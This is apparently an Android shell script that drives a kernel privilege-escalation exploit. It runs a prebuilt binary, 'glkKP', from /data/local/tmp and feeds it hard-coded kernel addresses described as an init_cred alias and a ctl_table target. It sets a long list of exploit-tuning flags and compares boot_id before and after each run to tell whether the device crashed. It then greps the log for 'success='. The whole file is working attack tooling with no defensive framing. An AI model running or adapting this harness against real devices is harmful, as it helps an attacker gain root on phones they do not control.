#!/system/bin/sh
# Scan one ctl_table slot with the *working* (SIGKICK) write:
#   $1 = tag  $2 = value (init_cred alias)  $3 = target
cd /data/local/tmp || exit 1
TAG=${1:-s0}
V=${2:-ffffff80037848d0}
T=${3:-ffffff8003bde700}
B0=$(cat /proc/sys/kernel/random/boot_id 2>&1)
env GLK_L5=1 GLK_L5_ORACLE=$V GLK_L5_ORACLE_T=$T GLK_SIGKICK=1 GLK_SHIFT=4 \
    GLK_CLEAN=1 GLK_OWNER_ZERO=1 GLK_RELEASE_PIPE=1 GLK_FAKE_TOP=1 \
    GLK_ONE_CALL=1 GLK_NO_FALLBACK=1 GLK_TASK_OWNER=1 GLK_ONE_SHOT=1 \
    GLK_ARM_CHILD=1 \
    timeout 400 ./glkKP --load-prebuilt-profile ./profile.bin > /data/local/tmp/ss_$TAG.log 2>&1
B1=$(cat /proc/sys/kernel/random/boot_id 2>&1)
echo "slot=$TAG T=$T"
echo "  before=$B0"
echo "  after =$B1"
grep -E 'success=' /data/local/tmp/ss_$TAG.log | tail -2
